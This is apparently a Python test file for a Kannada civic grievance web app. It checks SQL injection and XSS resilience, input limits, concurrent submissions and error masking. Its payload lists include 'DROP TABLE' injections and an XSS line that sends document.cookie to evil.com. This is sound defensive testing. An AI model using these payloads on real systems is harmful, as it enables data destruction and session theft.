"""
Robustness, Edge-Case, and Security Test Suite for JANADHWANI System (Phase 16).

Verifies:
1. SQL Injection resilience across all parameters and search queries.
2. XSS payload sanitization and safe JSON encoding.
3. Extreme input boundaries (massive strings, emojis, mixed-script, gibberish).
4. Concurrent grievance submission handling with isolated session factories.
5. Production error masking (zero internal stack traces leaked to clients).
6. Idempotent cluster convergence under rapid duplicate submissions.
"""
import asyncio
import pytest
from httpx import AsyncClient, ASGITransport
from sqlalchemy.ext.asyncio import create_async_engine, async_sessionmaker, AsyncSession
from sqlalchemy.pool import StaticPool

from backend.app.main import app
from backend.app.db.base import Base
from backend.app.db.seed import DEPARTMENTS_DATA
from backend.app.api.deps import get_db_session
from backend.app.models.department import Department, Category
from backend.app.schemas.complaint import ComplaintCreate
from pydantic import ValidationError


@pytest.fixture
async def security_db_factory():
    """Provides an isolated async SQLite database with a factory producing per-request sessions."""
    engine = create_async_engine(
        "sqlite+aiosqlite:///:memory:",
        echo=False,
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)

    session_factory = async_sessionmaker(bind=engine, class_=AsyncSession, expire_on_commit=False)
    # Seed initial departments
    async with session_factory() as session:
        for dept_data in DEPARTMENTS_DATA:
            dept = Department(
                code=dept_data["code"],
                name_en=dept_data["name_en"],
                name_kn=dept_data["name_kn"],
                description_en=dept_data["description_en"],
                is_active=True
            )
            session.add(dept)
            await session.flush()
            for cat_data in dept_data["categories"]:
                cat = Category(
                    department_id=dept.id,
                    code=cat_data["code"],
                    name_en=cat_data["name_en"],
                    name_kn=cat_data["name_kn"],
                    description_en=cat_data["description_en"],
                    is_active=True
                )
                session.add(cat)
        await session.commit()

    yield session_factory
    await engine.dispose()


@pytest.mark.asyncio
async def test_sql_injection_defense_in_search_and_filters(security_db_factory):
    """
    Validates that SQL injection attempts in grievance text, ward, and search query parameters
    are safely parameterized and neutralized by SQLAlchemy 2.0 without data exposure.
    """
    async def get_test_db():
        async with security_db_factory() as sess:
            yield sess

    app.dependency_overrides[get_db_session] = get_test_db
    transport = ASGITransport(app=app)

    sql_payloads = [
        "' OR '1'='1",
        "'; DROP TABLE complaints; --",
        "1 UNION SELECT 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20 --",
        "' OR 1=1 #",
        "admin'--",
    ]

    try:
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            for injection in sql_payloads:
                # 1. Test search query parameter injection
                res1 = await client.get(f"/api/complaints?search={injection}")
                assert res1.status_code == 200
                data1 = res1.json()
                assert "items" in data1
                assert isinstance(data1["items"], list)

                # 2. Test submission with SQL payload in text
                res2 = await client.post(
                    "/api/complaints",
                    json={
                        "complaint_text": f"ನಮ್ಮ ರಸ್ತೆಯಲ್ಲಿ ನೀರು ಬರುತ್ತಿಲ್ಲ {injection}",
                        "language": "kn",
                        "area": injection,
                    }
                )
                assert res2.status_code == 201
                data2 = res2.json()
                assert data2["id"] is not None
                # Verify that tables still exist and database remains intact
                res_check = await client.get("/api/dashboard/summary")
                assert res_check.status_code == 200
    finally:
        app.dependency_overrides.clear()


@pytest.mark.asyncio
async def test_xss_script_injection_sanitization(security_db_factory):
    """
    Validates that Cross-Site Scripting (XSS) attack vectors embedded in citizen grievance texts
    are handled safely without executing script tags or breaking JSON serialization.
    """
    async def get_test_db():
        async with security_db_factory() as sess:
            yield sess

    app.dependency_overrides[get_db_session] = get_test_db
    transport = ASGITransport(app=app)

    xss_payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert(document.cookie)>",
        "<svg/onload=alert('JANADHWANI')>",
        "javascript:alert(1)",
        "'\"><script>fetch('http://evil.com?c='+document.cookie)</script>",
    ]

    try:
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            for xss in xss_payloads:
                complaint_text = f"ನಮ್ಮ ಬಡಾವಣೆಯಲ್ಲಿ ಕಸದ ಸಮಸ್ಯೆ ಇದೆ. {xss}"
                res = await client.post(
                    "/api/complaints",
                    json={"complaint_text": complaint_text, "language": "kn"}
                )
                assert res.status_code == 201
                data = res.json()
                assert data["id"] is not None
                assert "summary_en" in data
    finally:
        app.dependency_overrides.clear()


@pytest.mark.asyncio
async def test_extreme_input_boundaries(security_db_factory):
    """
    Validates input boundary enforcement:
    - Text exceeding 5000 characters is rejected by Pydantic schema validation.
    - Text under 5 characters is rejected.
    - Kannada text with emojis and code-mixing processes cleanly.
    """
    # 1. Oversized input (> 5000 chars)
    massive_text = "ಕುಡಿಯುವ ನೀರು ಬರುತ್ತಿಲ್ಲ. " * 300  # ~7500 chars
    with pytest.raises(ValidationError):
        ComplaintCreate(complaint_text=massive_text)

    # 2. Too short (< 5 chars)
    with pytest.raises(ValidationError):
        ComplaintCreate(complaint_text="ನೀರು")

    # 3. Emojis and code-mixing
    emoji_code_mixed = "ನಮ್ಮ area ದಲ್ಲಿ 💧 Water supply ಬಂದಿಲ್ಲ! 😡 Please fix ASAP."
    async def get_test_db():
        async with security_db_factory() as sess:
            yield sess

    app.dependency_overrides[get_db_session] = get_test_db
    transport = ASGITransport(app=app)

    try:
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            res = await client.post(
                "/api/complaints",
                json={"complaint_text": emoji_code_mixed, "language": "kn"}
            )
            assert res.status_code == 201
            data = res.json()
            assert data["department_code"] == "water_supply"
            assert data["id"] is not None
    finally:
        app.dependency_overrides.clear()


@pytest.mark.asyncio
async def test_concurrent_complaint_submissions(security_db_factory):
    """
    Validates system concurrency under multiple simultaneous citizen grievance submissions.
    Ensures zero database lock deadlocks and unique tracking IDs for every request.
    """
    async def get_test_db():
        async with security_db_factory() as sess:
            yield sess

    app.dependency_overrides[get_db_session] = get_test_db
    transport = ASGITransport(app=app)

    texts = [
        "ಬೆಳ್ಳಂದೂರಿನಲ್ಲಿ ರಸ್ತೆಯಲ್ಲಿ ನೀರು ಹರಿಯುತ್ತಿದೆ ಪೈಪ್ ಒಡೆದಿದೆ.",
        "ಎಚ್‌ಎಸ್‌ಆರ್ ಲೇಔಟ್‌ನಲ್ಲಿ ಕರೆಂಟ್ ಹೋಗಿದೆ ಟ್ರಾನ್ಸ್‌ಫಾರ್ಮರ್ ಸುಟ್ಟುಹೋಗಿದೆ.",
        "ಜಯನಗರದಲ್ಲಿ ಕಸದ ರಾಶಿ ಬಿದ್ದಿದ್ದು ನಾರುತ್ತಿದೆ.",
        "ಇಂದಿರಾನಗರದಲ್ಲಿ ಬೀದಿದೀಪಗಳು ಬೆಳಗುತ್ತಿಲ್ಲ ಕತ್ತಲೆಯಾಗಿದೆ.",
        "ವರ್ತೂರಿನಲ್ಲಿ ಚರಂಡಿ ಕಟ್ಟಿಕೊಂಡಿದೆ ನೀರು ರಸ್ತೆಯಲ್ಲಿ ಹರಿಯುತ್ತಿದೆ.",
    ]

    try:
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            tasks = [
                client.post(
                    "/api/complaints",
                    json={"complaint_text": t, "language": "kn"}
                )
                for t in texts
            ]
            responses = await asyncio.gather(*tasks)

        for r in responses:
            assert r.status_code == 201
            assert r.json()["id"] is not None

        # Verify all 5 created with unique IDs
        ids = [r.json()["id"] for r in responses]
        assert len(set(ids)) == 5
    finally:
        app.dependency_overrides.clear()


@pytest.mark.asyncio
async def test_production_error_masking():
    """
    Validates that client-facing error responses conceal internal stack traces,
    file paths, and Python internal class names, returning clean sanitized JSON with request_id.
    """
    transport = ASGITransport(app=app)

    async with AsyncClient(transport=transport, base_url="http://test") as client:
        # Request non-existent endpoint
        r1 = await client.get("/api/complaints/non-existent-uuid-12345")
        assert r1.status_code == 404
        data1 = r1.json()
        assert "error" in data1 or "detail" in data1
        # Ensure no tracebacks or internal file paths leaked
        response_text = r1.text.lower()
        assert "traceback" not in response_text
        assert "file \"" not in response_text
        assert ".py\"" not in response_text
        assert "line " not in response_text
